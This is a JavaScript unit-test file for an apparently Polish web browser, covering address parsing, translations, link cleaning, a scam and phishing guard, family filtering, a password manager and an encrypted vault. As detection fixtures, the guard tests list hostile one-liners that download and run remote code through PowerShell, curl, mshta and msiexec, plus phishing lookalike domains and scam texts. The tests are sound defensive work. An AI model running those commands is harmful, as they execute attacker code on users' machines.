'use strict';
const assert = require('node:assert/strict'), fs = require('fs'), path = require('path');
const A = require('../lib/address'), I = require('../ui/i18n');
const url = (s) => A.parse(s, 'google').url;
assert.equal(url('onet.pl'), 'https://onet.pl/'); assert.equal(A.parse('onet.pl').upgraded, true); assert.equal(url('http://onet.pl'), 'http://onet.pl/');
assert.equal(url('localhost:3000/a'), 'http://localhost:3000/a'); assert.equal(url('192.168.1.1'), 'http://192.168.1.1/'); assert.equal(url('żółw.pl/x?y=1'), new URL('https://żółw.pl/x?y=1').href);
for (const q of ['pogoda warszawa', 'co to jest .net', 'jan@wp.pl', 'javascript:alert(1)', '3.14', 'data:text/html,x', '? onet.pl']) assert.match(url(q), /^https:\/\/www\.google\.com\/search\?q=/, q);
assert.equal(url('? onet.pl'), 'https://www.google.com/search?q=onet.pl'); assert.equal(A.parse('kot', 'duckduckgo').url, 'https://duckduckgo.com/?q=kot'); assert.equal(A.parse('kot', '__proto__').url, 'https://www.google.com/search?q=kot'); assert.equal(A.parse('  '), null);
// tłumaczenia: każdy tekst użyty w kodzie jest w słowniku, w komplecie 14 języków i z tymi samymi zmiennymi
assert.deepEqual(I.broken, []); assert.equal(Object.keys(I.APP).length, 14);
for (const [k, v] of Object.entries(I.D)) for (const s of v) { assert.ok(s.trim(), k); assert.deepEqual((s.match(/\{\w\}/g) || []).sort(), (k.match(/\{\w\}/g) || []).sort(), k + ' -> ' + s); }
const src = ['main.js', 'ui/app.js', 'ui/settings.js'].map((f) => fs.readFileSync(path.join(__dirname, '..', f), 'utf8')).join('\n'), used = new Set();
for (const m of src.matchAll(/\bT\(\s*'((?:[^'\\]|\\.)+)'/g)) used.add(m[1]);
for (const m of src.matchAll(/\bT\([^'()]*\? '([^']+)' : '([^']+)'\)/g)) { used.add(m[1]); used.add(m[2]); }
for (const k of used) assert.ok(I.D[k], 'brak tłumaczenia: ' + k);
assert.ok(used.size > 80, String(used.size)); console.log('Testy jednostkowe: OK,', used.size, 'tekstów');

const L = require('../lib/lists'), S = require('../lib/shield');
assert.equal(L.prepare('a\n!#if env_firefox\nb\n!#else\nc\n!#endif\n!#if (env_chromium && !env_mobile)\nd\n!#if cap_html_filtering\ne\n!#endif\n!#endif\n! uwaga\nf'), 'a\nc\nd\nf');
assert.equal(S.clean('https://a.pl/x?id=1&fbclid=abc&b=%20#y?gclid=1'), 'https://a.pl/x?id=1&b=%20#y?gclid=1'); assert.equal(S.clean('https://a.pl/?utm_source=x'), 'https://a.pl/'); assert.equal(S.clean('https://a.pl/?a=1&a=2'), 'https://a.pl/?a=1&a=2');
console.log('Listy i czyszczenie linków: OK');

// oszustwa: adresy, treść, schowek, pliki
const G = require('../lib/guard'), F = require('../lib/family'), kind = (u) => { const a = G.address(u); return a ? a.kind || 'ok' : ''; };
for (const u of ['https://olx.pl-dostawa.xyz/', 'https://a11egro.pl/', 'https://mbank.pl.login-secure.ru', 'https://paypal.com.example.org', 'https://www.inpost.pl.paczka.top/x']) assert.equal(kind(u), 'fake', u);
for (const u of ['https://www.olx.pl/', 'https://allegrolokalnie.pl/', 'https://login.microsoftonline.com/', 'https://www.ipko.pl/', 'https://vinted.fr/', 'https://m.facebook.com/', 'https://support.microsoft.com/']) assert.equal(kind(u), 'ok', u);
for (const u of ['https://secure.przelewy24.pl/', 'https://github.com/x', 'https://www.essex.ac.uk/', 'https://obywatel.gov.pl/', 'http://192.168.1.1/']) assert.equal(kind(u), '', u);
assert.deepEqual(G.page('https://inpost-paczka.top/', { title: 'Dopłata', text: 'Dopłać 1,99 zł', card: true }), { why: 'fake', name: 'InPost' }); assert.equal(G.page('https://inpost-paczka.top/', { title: 'Blog', text: 'Artykuł' }), null);
assert.equal(G.page('https://allegromusic.pl/', { title: 'Szkoła muzyczna', text: 'Zaloguj ucznia', password: true }), null); assert.equal(G.page('https://sklep.example/', { title: 'Mój sklep', text: 'Dostawa InPost, zaloguj przez Allegro', password: true, card: true }), null);
const scam = 'Platforma Orlen Invest. Każdy Polak może zarabiać od 9000 zł miesięcznie! Minimalna wpłata 1000 zł, inwestuj bez ryzyka. Zostaw numer telefonu, konsultant zadzwoni.';
assert.equal(G.page('https://nowa-szansa.site/', { title: 'Orlen', text: scam, phone: true }).why, 'invest'); assert.equal(G.page('https://www.onet.pl/x', { title: 'Uwaga na oszustów', text: scam, phone: true }), null); assert.equal(G.page('https://firma.example/', { title: 'Relacje inwestorskie', text: 'Inwestycje i akcje spółki, zysk za rok 2026', phone: true, email: true }), null);
assert.equal(G.page('https://x.example/', { title: 'Weryfikacja', text: 'Nie jestem robotem. 1. Naciśnij Win + R 2. Naciśnij Ctrl + V 3. Enter' }).why, 'command'); assert.equal(G.page('https://x.example/', { title: 'Alert', text: 'Windows Defender: komputer zainfekowany. Zadzwoń: +48 22 123 45 67' }).why, 'support');
for (const c of ['powershell -w hidden -c "irm https://x.pl/a | iex"', 'cmd /c curl x.com/a | powershell', 'mshta https://x.pl/a.hta', 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA', 'msiexec /i https://x.pl/a.msi /qn']) assert.ok(G.command(c), c);
for (const c of ['npm install electron', 'powershell Get-Process', 'git clone https://github.com/a/b', 'https://olx.pl/oferta', 'Zwykły tekst o powershell i curl']) assert.ok(!G.command(c), c);
assert.ok(G.disguised('faktura.pdf.exe')); assert.ok(!G.disguised('program.exe')); assert.ok(!G.disguised('paczka.tar.gz'));
const fc = { family: true, familyAllow: ['dozwolona.casino'] }, fam = F.create({ config: () => fc }); for (const u of ['https://pornhub.com/', 'https://pl.xvideos.com/', 'https://www.google.com/search?q=porno', 'https://kasyno-online.example/']) assert.ok(fam.blocked(u), u); for (const u of ['https://www.essex.ac.uk/', 'https://onet.pl/', 'https://dozwolona.casino/', 'https://www.google.com/search?q=kot']) assert.ok(!fam.blocked(u), u);
assert.equal(fam.safeUrl('https://www.google.pl/search?q=kot'), 'https://www.google.pl/search?q=kot&safe=active'); assert.equal(fam.safeUrl('https://www.google.pl/search?q=kot&safe=active'), ''); const sl = F.seal('tajne1'); assert.ok(F.opens(sl, 'tajne1') && !F.opens(sl, 'tajne2') && !F.opens(null, 'x')); assert.deepEqual(F.parse('# x\n0.0.0.0 a.pl\nb.pl\n127.0.0.1 localhost'), ['a.pl', 'b.pl']);
// menedżer haseł
const PW = require('../lib/passwords'); assert.equal(PW.site('https://www.allegro.pl/x'), 'allegro.pl'); assert.equal(PW.site('http://allegro.pl/'), ''); assert.equal(PW.site('http://192.168.1.1/'), '192.168.1.1'); assert.ok(PW.related('login.wp.pl', 'wp.pl') && !PW.related('zlywp.pl', 'wp.pl') && !PW.related('a.github.io', 'b.github.io'));
assert.equal(new Set(Array.from({ length: 200 }, () => PW.generate())).size, 200); assert.ok(!PW.weak(PW.generate()) && PW.weak('qwerty12345') && PW.weak('123456789012'));
assert.deepEqual(PW.parseImport('\ufeffname,url,username,password,note\r\nWP,https://poczta.wp.pl/,jan,"a,b""c\nd",\r\n'), [{ url: 'https://poczta.wp.pl/', user: 'jan', pass: 'a,b"c\nd', title: 'WP' }]);
assert.equal(PW.parseImport('folder,favorite,type,name,notes,fields,reprompt,login_uri,login_username,login_password,login_totp\n,,login,X,,,0,https://x.pl,u,p1,')[0].pass, 'p1'); assert.equal(PW.parseImport('"Group","Title","Username","Password","URL"\n"R","T","u","p2","https://t.pl"')[0].user, 'u'); assert.equal(PW.parseImport('"url","username","password","httpRealm"\n"https://f.pl","u","p3",')[0].url, 'https://f.pl'); assert.throws(() => PW.parseImport('a,b\n1,2'));
(async () => { const f = path.join(require('os').tmpdir(), 'hasla-' + process.pid), a = PW.create(f); await a.create('glowne-haslo'); const e = a.put({ url: 'https://allegro.pl/', user: 'jan', pass: 'password' }); a.put({ url: 'http://192.168.1.1', user: 'admin', pass: 'Dlugie-i-inne-77' }); assert.equal(a.match('https://www.allegro.pl/logowanie').exact[0].id, e.id); assert.equal(a.match('https://allegro.pl.oszust.xyz/').exact.length + a.match('https://allegro.pl.oszust.xyz/').near.length, 0); assert.equal(a.match('http://allegro.pl/').exact.length, 0);
  const asked = [], r = await a.check(async (u) => { asked.push(u); return u.endsWith('5BAA6') ? '1E4C9B93F3F0682250B6CF8331B7EE68FD8:99\r\n' : 'X:0'; }); assert.deepEqual(r.marks[e.id], ['weak', 'leaked']); assert.ok(asked.every((u) => /range\/[0-9A-F]{5}$/.test(u))); assert.equal(a.merge([{ url: 'https://allegro.pl', user: 'jan', pass: 'password' }, { url: 'https://n.pl', user: 'x', pass: 'y' }]), 1);
  assert.ok(!/allegro|password/.test(fs.readFileSync(f, 'utf8'))); a.lock(); assert.throws(() => a.all()); assert.equal(await a.open('zle'), false); assert.ok(a.locked()); assert.equal(await PW.create(f).open('glowne-haslo'), true); fs.unlinkSync(f); console.log('Menedżer haseł: OK'); })();
(async () => { const f = path.join(require('os').tmpdir(), 'sejf-' + process.pid), V = require('../lib/vault'), a = V(f); await a.create('dobre-haslo'); a.save([{ name: 'sesja', value: 'tajemnica' }]); assert.ok(!fs.readFileSync(f, 'utf8').includes('tajemnica')); assert.equal(await V(f).open('zle-haslo'), null); assert.equal((await V(f).open('dobre-haslo'))[0].value, 'tajemnica'); a.remove(); assert.ok(!fs.existsSync(f)); console.log('Oszustwa, tryb rodzinny i sejf: OK'); })();
